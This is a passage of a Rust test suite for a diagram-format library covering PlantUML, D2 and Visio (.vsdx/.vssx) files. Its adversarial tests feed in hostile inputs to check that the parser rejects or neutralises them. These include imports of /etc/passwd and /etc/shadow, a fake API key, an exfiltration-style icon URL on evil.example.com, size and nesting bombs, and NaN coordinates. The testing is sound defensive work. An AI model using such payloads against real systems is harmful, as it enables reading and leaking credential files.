            for forbidden in [
                "passwd",
                "shadow",
                "hosts",
                "evil",
                "secrets",
                "supersecretvalue",
                "leak_me_never",
                "EvilA",
                "EvilX",
                "InjectedEvilNode",
                "DefinelongEvilNode",
            ] {
                if t.contains(forbidden) || s.name.contains(forbidden) {
                    return Err(format!("PlantUML leaked forbidden token '{forbidden}' into shape"));
                }
            }
        }
        for l in &lines {
            for forbidden in [
                "/etc/passwd",
                "/etc/shadow",
                "/etc/hosts",
                "evil.example",
                "secrets.iuml",
                "supersecretvalue",
                "TOKEN",
                "leak_me_never",
                "EvilA",
            ] {
                if l.contains(forbidden) {
                    return Err(format!("PlantUML leaked '{forbidden}' into report line: {l}"));
                }
            }
        }
        // Non-container keyword opening `{` must be rejected cleanly.
        if plantuml::read(b"@startuml\nactor Bad {\n  x\n}\n@enduml\n").is_ok() {
            return Err("non-container 'actor Bad {' brace block was accepted".into());
        }
        // Also verify `launch::unprotect` passes `.puml`/`.plantuml` through untouched.
        let unp = launch::unprotect("puml", puml.as_bytes().to_vec(), None)?;
        if unp != puml.as_bytes() {
            return Err("launch::unprotect mutated PlantUML bytes".into());
        }
        Ok(())
    });

    // 96. PlantUML adversarial UTF-8 multi-byte identifiers & quotes (`"日本語"`, `"ééé"`),
    //     truncation on multi-byte boundaries, and binary/NUL rejection.
    r.run("plantuml-adversarial-utf8-multibyte-and-binary-rejection", || {
        let puml = format!(
            "@startuml 日本語ダイアグラム\n\
             package \"ééé クラスター\" as クラスター {{\n\
               rectangle \"日本語\" as 日本語\n\
               database \"ééé\" as ééé\n\
               component [日本語コンポーネント] as comp\n\
             }}\n\
             日本語 --> ééé : \"データ転送: ééé\"\n\
             ééé ..> comp : \"通知\"\n\
             note left of 日本語 : \"{}\"\n\
             @enduml\n",
            "日本".repeat(1_000) // 6,000 bytes > MAX_LABEL_BYTES (4,096) on 3-byte UTF-8 boundary
        );
        let (doc, loaded) = plantuml::read(puml.as_bytes()).map_err(|e| e.to_string())?;
        assert_diagram_finite(&doc, "plantuml-utf8")?;
        if doc.title != "日本語ダイアグラム" {
            return Err(format!("UTF-8 title mismatch: {:?}", doc.title));
        }
        assert_contains_labels(&doc, &["ééé クラスター", "日本語", "ééé", "データ転送: ééé"], "plantuml-utf8")?;
        if !loaded.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("expected Kind::Dropped note for oversized multi-byte UTF-8 note label".into());
        }
        // Binary / NUL / invalid UTF-8 must be rejected cleanly.
        if plantuml::read(b"@startuml\0\nA --> B\n@enduml").is_ok()
            || plantuml::read(b"\xFF\xFE\x00\x01").is_ok()
            || plantuml::read(b"@startuml\nA --> B\x07\n@enduml").is_ok()
        {
            return Err("binary/NUL/control-char PlantUML payload was accepted".into());
        }
        let native = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let _ = read_diagram(&native).map_err(|e| e.to_string())?;
        Ok(())
    });

    // 97. PlantUML adversarial oversized byte/line/line-length/node/edge/nesting bombs
    //     all refused cleanly with zero panic or OOM.
    r.run("plantuml-adversarial-size-line-node-edge-nesting-bombs", || {
        // 1. Oversized payload (> MAX_PUML_BYTES = 4 MiB)
        let big = vec![b' '; plantuml::MAX_PUML_BYTES + 1];
        if plantuml::read(&big).is_ok() {
            return Err("> 4 MiB PlantUML payload was accepted".into());
        }
        // 2. Line-count flood (> MAX_PUML_LINES = 50,000)
        let blank_flood = "\n".repeat(plantuml::MAX_PUML_LINES + 5);
        if plantuml::read(blank_flood.as_bytes()).is_ok() {
            return Err("> 50,000-line PlantUML flood was accepted".into());
        }
        // 3. Single oversized line (> MAX_LINE_BYTES = 8,192)
        let long_line = format!(
            "@startuml\nrectangle \"{}\"\n@enduml\n",
            "X".repeat(plantuml::MAX_LINE_BYTES + 32)
        );
        if plantuml::read(long_line.as_bytes()).is_ok() {
            return Err("> 8,192-byte PlantUML line was accepted".into());
        }
        // 4. Node bomb (> MAX_PUML_NODES = 2,000)
        let mut node_bomb = String::from("@startuml\n");
        for i in 0..=plantuml::MAX_PUML_NODES {
            node_bomb.push_str(&format!("rectangle N{i}\n"));
        }
        node_bomb.push_str("@enduml\n");
        if plantuml::read(node_bomb.as_bytes()).is_ok() {
            return Err("> 2,000-node PlantUML bomb was accepted".into());
        }
        // 5. Edge bomb (> MAX_PUML_EDGES = 8,000)
        let mut edge_bomb = String::from("@startuml\nrectangle A\nrectangle B\n");
        for _ in 0..=plantuml::MAX_PUML_EDGES {
            edge_bomb.push_str("A --> B\n");
        }
        edge_bomb.push_str("@enduml\n");
        if plantuml::read(edge_bomb.as_bytes()).is_ok() {
            return Err("> 8,000-edge PlantUML bomb was accepted".into());
        }
        // 6. Nesting depth bomb (> MAX_PACKAGE_DEPTH = 16)
        let mut deep_bomb = String::from("@startuml\n");
        for i in 0..=plantuml::MAX_PACKAGE_DEPTH {
            deep_bomb.push_str(&format!("package P{i} {{\n"));
        }
        for _ in 0..=plantuml::MAX_PACKAGE_DEPTH {
            deep_bomb.push_str("}\n");
        }
        deep_bomb.push_str("@enduml\n");
        if plantuml::read(deep_bomb.as_bytes()).is_ok() {
            return Err("> 16-deep nested PlantUML package bomb was accepted".into());
        }
        Ok(())
    });

    // 98. PlantUML -> `.odiagram` -> `.vsdx` -> `.odiagram` cross-format round-trip!
    r.run("plantuml-odiagram-vsdx-odiagram-cross-format-roundtrip", || {
        let puml = r#"
@startuml Payment Pipeline
left to right direction
package "Frontend" as fe {
  actor "Buyer" as buyer
  [Checkout App] as app
}
package "Backend" as be {
  rectangle "Payment API" as pay #DBEAFE
  database "Ledger DB" as ledger
}
buyer --> app : submit cart
app --> pay : authorize
pay ..> ledger : record tx
@enduml
"#;
        let (doc, _) = plantuml::read(puml.as_bytes()).map_err(|e| format!("plantuml::read: {e}"))?;
        let orig_shapes = doc.pages[0].shapes.len();
        let orig_connects = doc.pages[0].connects.len();

        let od1 = write_diagram(&doc, None).map_err(|e| format!("write .odiagram 1: {e}"))?;
        let d1 = read_diagram(&od1).map_err(|e| format!("read .odiagram 1: {e}"))?;

        let vsdx_bytes = vsdx::write(&d1, Vec::new()).map_err(|e| format!("vsdx::write: {e}"))?;
        let (d2, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("vsdx::read: {e}"))?;

        let od2 = write_diagram(&d2, None).map_err(|e| format!("write .odiagram 2: {e}"))?;
        let d3 = read_diagram(&od2).map_err(|e| format!("read .odiagram 2: {e}"))?;

        assert_diagram_finite(&d3, "plantuml-vsdx-rt")?;
        if d3.pages[0].shapes.len() != orig_shapes {
            return Err(format!(
                "shape count drifted across PlantUML->odiagram->vsdx->odiagram: orig={orig_shapes}, got={}",
                d3.pages[0].shapes.len()
            ));
        }
        if d3.pages[0].connects.len() != orig_connects {
            return Err(format!(
                "connects drifted across PlantUML->odiagram->vsdx->odiagram: orig={orig_connects}, got={}",
                d3.pages[0].connects.len()
            ));
        }
        let containers = d3.pages[0]
            .shapes
            .iter()
            .filter(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .count();
        if containers != 2 {
            return Err(format!("expected 2 preserved containers after VSDX round-trip, got {containers}"));
        }
        assert_contains_labels(
            &d3,
            &["Frontend", "Backend", "Buyer", "Checkout App", "Payment API", "Ledger DB", "authorize", "record tx"],
            "plantuml-vsdx-rt",
        )?;
        let items = draw_page(&d3, 0, &StubFonts, &DrawOptions::default());
        if items.is_empty() {
            return Err("draw_page produced 0 items after cross-format round-trip".into());
        }
        Ok(())
    });

    // 99. D2 nested containers + `direction: right` + typed shapes (`cylinder`/`diamond`/`person`)
    //     + `style.fill`/`stroke`/`stroke-dash`/`opacity`/`font-color`.
    r.run("d2-nested-containers-direction-right-shapes-styles", || {
        let src = r##"
# Cloud service pipeline
direction: right

vpc: Production VPC {
  subnet: Private Subnet {
    actor: End User {
      shape: person
    }
    router: Auth Check {
      shape: diamond
      style.fill: "#fef3c7"
      style.stroke: "#d97706"
      style.stroke-dash: 4
      style.opacity: 0.85
      style.font-color: "#1e293b"
    }
    db: Primary Ledger {
      shape: cylinder
      style: {
        fill: "#dbeafe"
        stroke: "#1d4ed8"
      }
    }
    actor -> router: HTTPS
    router -> db: SQL
  }
}
"##;
        let (doc, loaded) = d2::read(src.as_bytes()).map_err(|e| e.to_string())?;
        assert_diagram_finite(&doc, "d2-containers")?;
        if loaded.nodes != 3 || loaded.edges != 2 {
            return Err(format!(
                "expected 3 nodes & 2 edges, got nodes={} edges={}",
                loaded.nodes, loaded.edges
            ));
        }
        let page = &doc.pages[0];
        let containers: Vec<&Shape> = page
            .shapes
            .iter()
            .filter(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .collect();
        if containers.len() != 2 {
            return Err(format!("expected 2 nested containers, got {}", containers.len()));
        }
        if !containers.iter().any(|c| c.text.plain_string() == "Production VPC" && c.structure.members.len() == 1) {
            return Err("missing outer Production VPC container with 1 child container".into());
        }
        if !containers.iter().any(|c| c.text.plain_string() == "Private Subnet" && c.structure.members.len() == 3) {
            return Err("missing inner Private Subnet container with 3 member shapes".into());
        }
        let router = page
            .shapes
            .iter()
            .find(|s| s.text.plain_string() == "Auth Check")
            .ok_or("missing Auth Check shape")?;
        if router.style.fill != Some(Fill::Solid(Color::rgb(0xFE, 0xF3, 0xC7))) {
            return Err(format!("router fill mismatch: {:?}", router.style.fill));
        }
        let st = router.style.stroke.as_ref().ok_or("missing router stroke")?;
        if st.color != Some(Color::rgb(0xD9, 0x77, 0x06)) || st.dash != DashPattern::Dash {
            return Err(format!("router stroke mismatch: {st:?}"));
        }
        if (router.style.opacity.unwrap_or(1.0) - 0.85).abs() > 1e-4 {
            return Err(format!("router opacity mismatch: {:?}", router.style.opacity));
        }
        let actor = page
            .shapes
            .iter()
            .find(|s| s.text.plain_string() == "End User")
            .ok_or("missing End User shape")?;
        let db = page
            .shapes
            .iter()
            .find(|s| s.text.plain_string() == "Primary Ledger")
            .ok_or("missing Primary Ledger shape")?;
        if !(actor.xform.pin_x < router.xform.pin_x && router.xform.pin_x < db.xform.pin_x) {
            return Err(format!(
                "direction: right failed LR order: actor={}, router={}, db={}",
                actor.xform.pin_x, router.xform.pin_x, db.xform.pin_x
            ));
        }
        let items = draw_page(&doc, 0, &StubFonts, &DrawOptions::default());
        if items.is_empty() {
            return Err("draw_page produced 0 items for D2 diagram".into());
        }
        let od = write_diagram(&doc, None).map_err(|e| e.to_string())?;
        let rt = read_diagram(&od).map_err(|e| e.to_string())?;
        if rt.pages[0].shapes.len() != doc.pages[0].shapes.len() {
            return Err("D2 .odiagram round-trip shape count mismatch".into());
        }
        Ok(())
    });

    // 100. D2 dot-chained paths + chained/bidirectional arrows (`a -> b <-> c`) + `<-`/`--`
    //      + `sql_table`/`class` shapes.
    r.run("d2-dot-chained-paths-and-chained-bidirectional-arrows", || {
        let src = r#"
vpc.subnet.api: API Gateway
vpc.subnet.cache: Redis Cache
vpc.subnet.db: Primary DB
vpc.subnet.db.shape: cylinder
vpc.subnet.api -> vpc.subnet.cache <-> vpc.subnet.db: sync
vpc.subnet.cache <- vpc.subnet.api: invalidate
vpc.subnet.api -- vpc.subnet.db: healthcheck

schema: Users {
  shape: sql_table
  id: uuid {constraint: primary_key}
  email: text
}
vpc.subnet.db -> schema
"#;
        let (doc, loaded) = d2::read(src.as_bytes()).map_err(|e| e.to_string())?;
        assert_diagram_finite(&doc, "d2-dot-paths")?;
        if loaded.nodes != 4 || loaded.edges != 5 {
            return Err(format!(
                "expected 4 nodes & 5 edges, got nodes={} edges={}",
                loaded.nodes, loaded.edges
            ));
        }
        let page = &doc.pages[0];
        let containers = page
            .shapes
            .iter()
            .filter(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .count();
        if containers != 2 {
            return Err(format!("expected 2 dot-path containers (vpc, vpc.subnet), got {containers}"));
        }
        let conns: Vec<&Shape> = page.shapes.iter().filter(|s| s.line_1d.is_some()).collect();
        if conns.len() != 5 {
            return Err(format!("expected 5 connectors, got {}", conns.len()));
        }
        let has_bidir = conns
            .iter()
            .any(|c| c.style.stroke.as_ref().is_some_and(|s| s.begin_arrow == 4 && s.end_arrow == 4));
        let has_rev = conns
            .iter()
            .any(|c| c.style.stroke.as_ref().is_some_and(|s| s.begin_arrow == 4 && s.end_arrow == 0));
        let has_undir = conns
            .iter()
            .any(|c| c.style.stroke.as_ref().is_some_and(|s| s.begin_arrow == 0 && s.end_arrow == 0));
        if !has_bidir || !has_rev || !has_undir {
            return Err(format!(
                "missing expected arrow kinds: bidir={has_bidir} rev={has_rev} undir={has_undir}"
            ));
        }
        assert_contains_labels(&doc, &["API Gateway", "Redis Cache", "Primary DB", "sync", "invalidate"], "d2-dot")?;
        Ok(())
    });

    // 101. D2 adversarial `...@/etc/passwd` import + `vars`/`scenarios`/`layers`/`icon` refusal:
    //      must emit `Kind::Inert` notes with ZERO path/secret leakage!
    r.run("d2-adversarial-import-and-vars-refusal-zero-leak", || {
        let src = r#"
...@/etc/passwd
...@./secrets/prod.d2
shadow_import: @/etc/shadow
vars: {
  api_key: "SUPER_SECRET_D2_KEY_12345"
}
scenarios: {
  s1: { evil_a -> evil_b }
}
layers: {
  l1: { evil_c -> evil_d }
}
safe_app: Safe App {
  icon: https://evil.example.com/exfil?tok=LEAK_ME
  link: file:///etc/hosts
}
safe_db: Safe DB
safe_app -> safe_db: ok
"#;
        let (doc, loaded) = d2::read(src.as_bytes()).map_err(|e| e.to_string())?;
        assert_diagram_finite(&doc, "d2-inert")?;
        if loaded.nodes != 2 || loaded.edges != 1 {
            return Err(format!(
                "expected 2 safe nodes & 1 edge, got nodes={} edges={}",
                loaded.nodes, loaded.edges
            ));
        }
        let lines = loaded.report.lines();
        if !lines.iter().any(|l| l.starts_with("inert\t") && l.contains("import")) {
            return Err(format!("missing Kind::Inert import note: {lines:?}"));
        }
        if !lines.iter().any(|l| l.starts_with("inert\t") && l.contains("vars/scenarios/layers")) {
            return Err(format!("missing Kind::Inert vars/scenarios/layers note: {lines:?}"));
        }
        let forbidden = [
            "/etc/passwd",
            "passwd",
            "/etc/shadow",
            "prod.d2",
            "SUPER_SECRET_D2_KEY_12345",
            "evil.example.com",
            "LEAK_ME",
            "/etc/hosts",
            "evil_a",
            "evil_c",
        ];
        for l in &lines {
            for tok in forbidden {
                if l.contains(tok) {
                    return Err(format!("D2 report leaked '{tok}' in line: {l}"));
                }
            }
        }
        for s in &doc.pages[0].shapes {
            let txt = s.text.plain_string();
            for tok in forbidden {
                if s.name.contains(tok) || txt.contains(tok) {
                    return Err(format!("D2 shape leaked '{tok}'"));
                }
            }
        }
        // Standalone import-only file must also succeed with Kind::Inert and zero leakage.
        let (only_doc, only_loaded) = d2::read(b"...@/etc/passwd\n").map_err(|e| e.to_string())?;
        if !only_doc.pages[0].shapes.is_empty() {
            return Err("import-only D2 file created unexpected shapes".into());
        }
        let only_lines = only_loaded.report.lines();
        if !only_lines.iter().any(|l| l.starts_with("inert\t"))
            || only_lines.iter().any(|l| l.contains("/etc/passwd"))
        {
            return Err(format!("import-only D2 report invalid: {only_lines:?}"));
        }
        // `launch::unprotect` passes `.d2` bytes through unchanged.
        let unp = launch::unprotect("d2", src.as_bytes().to_vec(), None)?;
        if unp != src.as_bytes() {
            return Err("launch::unprotect mutated D2 bytes".into());
        }
        Ok(())
    });

    // 102. D2 adversarial UTF-8 multi-byte identifiers/labels (`"日本語"`, `"ééé"`),
    //      binary/NUL rejection, and deep-nesting/node/edge/line/byte bomb bounds.
    r.run("d2-adversarial-utf8-multibyte-and-nesting-node-bombs", || {
        let src = format!(
            "\"クラスター\": {{\n\
               \"日本語\": \"日本語ノード\"\n\
               \"ééé\": \"{}\"\n\
               \"日本語\" -> \"ééé\": \"データ転送 🚀\"\n\
             }}\n",
            "日本".repeat(1_000) // 6,000 bytes > MAX_LABEL_BYTES (4,096) on 3-byte UTF-8 boundary
        );
        let (doc, loaded) = d2::read(src.as_bytes()).map_err(|e| e.to_string())?;
        assert_diagram_finite(&doc, "d2-utf8")?;
        assert_contains_labels(&doc, &["クラスター", "日本語ノード", "データ転送 🚀"], "d2-utf8")?;
        if !loaded.report.lines().iter().any(|l| l.starts_with("dropped\t")) {
            return Err("expected Kind::Dropped note for oversized multi-byte UTF-8 D2 label".into());
        }
        // Binary / NUL / invalid UTF-8 / control-char rejection.
        if d2::read(b"a -> b\0\n").is_ok()
            || d2::read(b"\xFF\xFE\x00\x01").is_ok()
            || d2::read(b"a -> b\x07\n").is_ok()
        {
            return Err("binary/NUL/control-char D2 input was accepted".into());
        }
        // 1. Oversized payload (> MAX_D2_BYTES = 4 MiB)
        let big = vec![b' '; d2::MAX_D2_BYTES + 1];
        if d2::read(&big).is_ok() {
            return Err("> 4 MiB D2 payload was accepted".into());
        }
        // 2. Line-count flood (> MAX_D2_LINES = 50,000)
        let line_flood = "\n".repeat(d2::MAX_D2_LINES + 5);
        if d2::read(line_flood.as_bytes()).is_ok() {
            return Err("> MAX_D2_LINES D2 flood was accepted".into());
        }
        // 3. Single oversized line (> MAX_LINE_BYTES = 8,192)
        let long_line = format!("a: \"{}\"\n", "X".repeat(d2::MAX_LINE_BYTES + 32));
        if d2::read(long_line.as_bytes()).is_ok() {
            return Err("> MAX_LINE_BYTES D2 line was accepted".into());
        }
        // 4. Deep brace nesting bomb (> MAX_D2_DEPTH = 16)
        let mut deep_brace = String::new();
        for i in 0..=d2::MAX_D2_DEPTH {
            deep_brace.push_str(&format!("g{i}: {{\n"));
        }
        for _ in 0..=d2::MAX_D2_DEPTH {
            deep_brace.push_str("}\n");
        }
        if d2::read(deep_brace.as_bytes()).is_ok() {
            return Err("> MAX_D2_DEPTH brace bomb was accepted".into());
        }
        // 5. Deep dot-path nesting bomb (> MAX_D2_DEPTH = 16)
        let deep_dot = (0..=d2::MAX_D2_DEPTH)
            .map(|i| format!("n{i}"))
            .collect::<Vec<_>>()
            .join(".");
        if d2::read(deep_dot.as_bytes()).is_ok() {
            return Err("> MAX_D2_DEPTH dot-path bomb was accepted".into());
        }
        // 6. Node bomb (> MAX_D2_NODES = 2,000)
        let mut node_bomb = String::new();
        for i in 0..=d2::MAX_D2_NODES {
            node_bomb.push_str(&format!("n{i}\n"));
        }
        if d2::read(node_bomb.as_bytes()).is_ok() {
            return Err("> MAX_D2_NODES D2 bomb was accepted".into());
        }
        // 7. Edge bomb (> MAX_D2_EDGES = 8,000)
        let mut edge_bomb = String::from("a\nb\n");
        for _ in 0..=d2::MAX_D2_EDGES {
            edge_bomb.push_str("a -> b\n");
        }
        if d2::read(edge_bomb.as_bytes()).is_ok() {
            return Err("> MAX_D2_EDGES D2 bomb was accepted".into());
        }
        Ok(())
    });

    // 103. D2 -> `.odiagram` -> `.vsdx` -> `.odiagram` cross-format round-trip!
    r.run("d2-odiagram-vsdx-odiagram-cross-format-roundtrip", || {
        let src = r##"
direction: right
edge: Edge Tier {
  cdn: CDN { shape: cloud }
  waf: WAF { shape: hexagon }
}
core: Core Tier {
  api: Orders API {
    style.fill: "#dbeafe"
    style.stroke: "#1d4ed8"
  }
  ledger: Ledger DB { shape: cylinder }
}
edge.cdn -> edge.waf: TLS
edge.waf -> core.api: forward
core.api -> core.ledger: write tx
"##;
        let (doc, _) = d2::read(src.as_bytes()).map_err(|e| format!("d2::read: {e}"))?;
        let orig_shapes = doc.pages[0].shapes.len();
        let orig_connects = doc.pages[0].connects.len();

        let od1 = write_diagram(&doc, None).map_err(|e| format!("write .odiagram 1: {e}"))?;
        let d1 = read_diagram(&od1).map_err(|e| format!("read .odiagram 1: {e}"))?;

        let vsdx_bytes = vsdx::write(&d1, Vec::new()).map_err(|e| format!("vsdx::write: {e}"))?;
        let (d2_doc, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("vsdx::read: {e}"))?;

        let od2 = write_diagram(&d2_doc, None).map_err(|e| format!("write .odiagram 2: {e}"))?;
        let d3 = read_diagram(&od2).map_err(|e| format!("read .odiagram 2: {e}"))?;

        assert_diagram_finite(&d3, "d2-vsdx-rt")?;
        if d3.pages[0].shapes.len() != orig_shapes {
            return Err(format!(
                "shape count drifted across D2->odiagram->vsdx->odiagram: orig={orig_shapes}, got={}",
                d3.pages[0].shapes.len()
            ));
        }
        if d3.pages[0].connects.len() != orig_connects {
            return Err(format!(
                "connects drifted across D2->odiagram->vsdx->odiagram: orig={orig_connects}, got={}",
                d3.pages[0].connects.len()
            ));
        }
        let containers = d3.pages[0]
            .shapes
            .iter()
            .filter(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .count();
        if containers != 2 {
            return Err(format!("expected 2 preserved containers after VSDX round-trip, got {containers}"));
        }
        assert_contains_labels(
            &d3,
            &["Edge Tier", "Core Tier", "CDN", "WAF", "Orders API", "Ledger DB", "write tx"],
            "d2-vsdx-rt",
        )?;
        let items = draw_page(&d3, 0, &StubFonts, &DrawOptions::default());
        if items.is_empty() {
            return Err("draw_page produced 0 items after D2 cross-format round-trip".into());
        }
        Ok(())
    });

    // 104. `.vsdx` `<Shape Type="Guide">` horizontal & vertical guide lossless round-trip
    //      (plus hostile NaN/Inf/garbage coords & `> MAX_GUIDES_PER_PAGE` bounds).
    r.run("vsdx-guide-shapes-lossless-roundtrip-and-hostile-bounds", || {
        let mut doc = Diagram::new();
        let mut page = Page::new(1, "Guided");
        page.width_in = 11.0;
        page.height_in = 8.5;
        let mut rect = Shape::new_rect(1, 2.0, 2.0, 2.5, 1.25);
        rect.text = ShapeText::plain("Anchored Box");
        page.add_shape(rect);
        page.guides.push(Guide { id: 100, axis: GuideAxis::Horizontal, pos_in: 4.25 });
        page.guides.push(Guide { id: 101, axis: GuideAxis::Vertical, pos_in: 3.75 });
        page.guides.push(Guide { id: 102, axis: GuideAxis::Horizontal, pos_in: 7.0 });
        doc.pages = vec![page];

        // `.odiagram` -> `.vsdx` -> `.odiagram` lossless guide round-trip.
        let od1 = write_diagram(&doc, None).map_err(|e| format!("write .odiagram 1: {e}"))?;
        let d1 = read_diagram(&od1).map_err(|e| format!("read .odiagram 1: {e}"))?;
        let vsdx_bytes = vsdx::write(&d1, Vec::new()).map_err(|e| format!("vsdx::write: {e}"))?;
        let (d2_doc, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("vsdx::read: {e}"))?;
        let od2 = write_diagram(&d2_doc, None).map_err(|e| format!("write .odiagram 2: {e}"))?;
        let d3 = read_diagram(&od2).map_err(|e| format!("read .odiagram 2: {e}"))?;

        assert_diagram_finite(&d3, "vsdx-guides-rt")?;
        if d3.pages[0].shapes.len() != 1 {
            return Err(format!(
                "guides must not double-emit as visible shapes; expected 1 shape, got {}",
                d3.pages[0].shapes.len()
            ));
        }
        if d3.pages[0].guides.len() != 3 {
            return Err(format!("expected 3 guides after round-trip, got {}", d3.pages[0].guides.len()));
        }
        let want = [
            (GuideAxis::Horizontal, 4.25),
            (GuideAxis::Vertical, 3.75),
            (GuideAxis::Horizontal, 7.0),
        ];
        for (idx, (want_ax, want_pos)) in want.iter().enumerate() {
            let g = d3.pages[0].guides[idx];
            if g.axis != *want_ax || (g.pos_in - *want_pos).abs() > 1e-6 {
                return Err(format!("guide[{idx}] drifted: got {g:?}, want ({want_ax:?}, {want_pos})"));
            }
        }

        // Helper to craft hostile page1.xml Guide packages.
        let build_guide_vsdx = |shapes_xml: &str| -> Result<Vec<u8>, String> {
            let mut zw = ZipWriter::new(Vec::new());
            zw.add_stored(
                "[Content_Types].xml",
                br#"<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/visio/document.xml" ContentType="application/vnd.ms-visio.drawing.main+xml"/><Override PartName="/visio/pages/pages.xml" ContentType="application/vnd.ms-visio.pages+xml"/><Override PartName="/visio/pages/page1.xml" ContentType="application/vnd.ms-visio.page+xml"/></Types>"#,
            ).map_err(|e| e.to_string())?;
            zw.add_stored(
                "_rels/.rels",
                br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/document" Target="visio/document.xml"/></Relationships>"#,
            ).map_err(|e| e.to_string())?;
            zw.add_stored(
                "visio/document.xml",
                br#"<?xml version="1.0" encoding="UTF-8"?><VisioDocument xmlns="http://schemas.microsoft.com/office/visio/2012/main"/>"#,
            ).map_err(|e| e.to_string())?;
            zw.add_stored(
                "visio/_rels/document.xml.rels",
                br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/pages" Target="pages/pages.xml"/></Relationships>"#,
            ).map_err(|e| e.to_string())?;
            zw.add_stored(
                "visio/pages/pages.xml",
                br#"<?xml version="1.0" encoding="UTF-8"?><Pages xmlns="http://schemas.microsoft.com/office/visio/2012/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><Page ID="1" Name="P1"><Rel r:id="rId1"/></Page></Pages>"#,
            ).map_err(|e| e.to_string())?;
            zw.add_stored(
                "visio/pages/_rels/pages.xml.rels",
                br#"<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.microsoft.com/visio/2010/relationships/page" Target="page1.xml"/></Relationships>"#,
            ).map_err(|e| e.to_string())?;
            let page_xml = format!(
                r#"<?xml version="1.0" encoding="UTF-8"?><PageContents xmlns="http://schemas.microsoft.com/office/visio/2012/main"><Shapes>{shapes_xml}</Shapes></PageContents>"#
            );
            zw.add_stored("visio/pages/page1.xml", page_xml.as_bytes()).map_err(|e| e.to_string())?;
            zw.finish().map_err(|e| e.to_string())
        };

        // Hostile NaN / Inf / garbage coordinates refused.
        for bad in [
            r#"<Shape ID="1" Type="Guide"><Cell N="PinX" V="NaN"/><Cell N="Angle" V="1.5707963"/></Shape>"#,
            r#"<Shape ID="1" Type="Guide"><Cell N="BeginY" V="Inf"/><Cell N="EndY" V="Inf"/><Cell N="BeginX" V="0"/><Cell N="EndX" V="11"/></Shape>"#,
            r#"<Shape ID="1" Type="Guide"><Cell N="PinY" V="not-a-number"/><Cell N="Angle" V="0"/></Shape>"#,
        ] {
            let pkg = build_guide_vsdx(bad)?;
            if vsdx::read(&pkg).is_ok() {
                return Err(format!("hostile Guide shape was accepted: {bad}"));
            }
        }

        // Hostile > MAX_GUIDES_PER_PAGE bomb refused.
        let mut excess = String::new();
        for i in 1..=(MAX_GUIDES_PER_PAGE + 1) {
            excess.push_str(&format!(
                r#"<Shape ID="{i}" Type="Guide"><Cell N="PinY" V="2.0"/><Cell N="Angle" V="0"/></Shape>"#
            ));
        }
        let excess_pkg = build_guide_vsdx(&excess)?;
        if vsdx::read(&excess_pkg).is_ok() {
            return Err("> MAX_GUIDES_PER_PAGE Guide bomb was accepted".into());
        }
        Ok(())
    });

    // 105 (104th adversarial case). `.vssx` custom master round-trip (`.vssx` <-> `.ostencil` <-> `.vssx`).
    r.run("vssx-custom-master-roundtrip", || {
        let mut m_shape = Shape::new_rect(1, 0.0, 0.0, 2.2, 1.1);
        m_shape.name = "MicroserviceNode".into();
        m_shape.style.fill = Some(Fill::Solid(Color::rgb(0xDB, 0xEA, 0xFE)));
        m_shape.style.stroke = Some(Stroke {
            color: Some(Color::rgb(0x1D, 0x4E, 0xD8)),
            width_pt: 1.5,
            rounding_in: 0.12,
            ..Default::default()
        });
        m_shape.text = ShapeText::plain("Service");
        m_shape.connection_points = vec![
            ConnectionPoint {
                ix: Some(0),
                name: Some("Top".into()),
                x: 1.1,
                y: 1.1,
                dir_x: 0.0,
                dir_y: 1.0,
                kind: 0,
                del: false,
            },
            ConnectionPoint {
                ix: Some(1),
                name: Some("Bottom".into()),
                x: 1.1,
                y: 0.0,
                dir_x: 0.0,
                dir_y: -1.0,
                kind: 0,
                del: false,
            },
        ];
        m_shape.properties.push(ShapeProperty {
            name: "Owner".into(),
            label: "Owner Team".into(),
            value: "Platform".into(),
            prop_type: PropType::String,
            ..Default::default()
        });

        let master = Master {
            id: 7,
            name: "Microservice".into(),
            prompt: "Custom microservice box".into(),
            unique_id: "{A1B2C3D4-0001-4000-8000-000000000007}".into(),
            master_type: MasterType::Normal,
            shapes: vec![m_shape],
            root_shapes: vec![1],
            icon_png: None,
        };
        let stencil = Stencil {
            name: "Custom Cloud Stencil".into(),
            theme: Theme::default(),
            masters: vec![master],
            media: Vec::new(),
        };

        // `.vssx` write -> read -> `.ostencil` write -> read -> `.vssx` write -> read.
        let vssx1 = vsdx::write_stencil(&stencil, Vec::new()).map_err(|e| format!("write_stencil 1: {e}"))?;
        let (s1, _) = vsdx::read_stencil(&vssx1).map_err(|e| format!("read_stencil 1: {e}"))?;
        let ost = write_stencil(&s1).map_err(|e| format!("write .ostencil: {e}"))?;
        let s2 = read_stencil(&ost).map_err(|e| format!("read .ostencil: {e}"))?;
        let vssx2 = vsdx::write_stencil(&s2, Vec::new()).map_err(|e| format!("write_stencil 2: {e}"))?;
        let (s3, _) = vsdx::read_stencil(&vssx2).map_err(|e| format!("read_stencil 2: {e}"))?;

        if s3.masters.len() != 1 {
            return Err(format!("expected 1 custom master after .vssx round-trip, got {}", s3.masters.len()));
        }
        let m = &s3.masters[0];
        if m.name != "Microservice" || m.shapes.len() != 1 {
            return Err(format!("custom master metadata drifted: name={:?} shapes={}", m.name, m.shapes.len()));
        }
        let sh = &m.shapes[0];
        if sh.text.plain_string() != "Service" {
            return Err(format!("custom master text drifted: {:?}", sh.text.plain_string()));
        }
